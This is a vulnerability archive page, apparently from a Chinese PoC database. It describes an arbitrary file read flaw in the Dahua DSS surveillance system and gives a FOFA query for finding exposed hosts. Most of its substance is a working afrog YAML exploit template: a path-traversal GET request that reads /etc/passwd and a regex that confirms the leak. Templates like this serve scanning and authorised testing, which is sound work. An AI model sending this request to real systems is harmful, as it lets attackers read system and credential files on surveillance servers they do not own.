---
title: 'dahua-dss-attachment-downloadatt-fileread: Dahua DSS Attachment Downloadatt Fileread'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: Dahua DSS Attachment
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-dss-attachment-downloadatt-fileread.yaml
biupoc_url: https://poc.biu.life/ti/hUsAYkCKFOMS1kKouhSLSFXQZpXsFnPP_uLxs7ASWlBc-5419xaW2fCyzobRrn3ACwVBI4A6xrjVQH-JbLbBjb6xBrzPA4GYayRL5_vf4jJOdwHOtQ
references:
- https://www.cnblogs.com/pursue-security/p/17738749.html
- https://github.com/emadshanab/goby-poc/blob/main/Dahua-DSS-System-Arbitrary-file-download-CNVD-2020-61986.json
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://github.com/fliggyaa/fscanpoc
- https://www.cmd8.com/post/1760.html
- https://github.com/projectdiscovery/nuclei-templates/issues/9423
---

# dahua-dss-attachment-downloadatt-fileread: Dahua DSS Attachment Downloadatt Fileread

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hUsAYkCKFOMS1kKouhSLSFXQZpXsFnPP_uLxs7ASWlBc-5419xaW2fCyzobRrn3ACwVBI4A6xrjVQH-JbLbBjb6xBrzPA4GYayRL5_vf4jJOdwHOtQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dahua DSS Attachment
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

大华DSS数字监控系统  attachment_downloadByUrlAtt.action接口存在任意文件读取漏洞fofa: app="dahua-DSS"

## PoC

```yaml
id: dahua-dss-attachment-downloadatt-fileread

info:
  name: Dahua DSS Attachment Downloadatt Fileread
  author: zan8in
  severity: high
  verified: true
  description: |-
    大华DSS数字监控系统  attachment_downloadByUrlAtt.action接口存在任意文件读取漏洞
    fofa: app="dahua-DSS"
  reference:
    - https://github.com/zan8in/afrog-pocs/pull/1
  tags: fileread,dahua
  created: 2024/12/31

rules:
  r0:
    request:
      method: GET
      path: /portal/attachment_downloadAtt.action?filePath=../../../../../../etc/passwd
    expression: response.status == 200 &&  "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_dahua-dss-attachment-downloadatt-fileread-dahua-dss-attachment-downloadatt-fileread.yaml`](../../pocs/2025/2025_dahua-dss-attachment-downloadatt-fileread-dahua-dss-attachment-downloadatt-fileread.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-dss-attachment-downloadatt-fileread.yaml
- https://www.cnblogs.com/pursue-security/p/17738749.html
- https://github.com/emadshanab/goby-poc/blob/main/Dahua-DSS-System-Arbitrary-file-download-CNVD-2020-61986.json
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://github.com/fliggyaa/fscanpoc
- https://www.cmd8.com/post/1760.html
- https://github.com/projectdiscovery/nuclei-templates/issues/9423
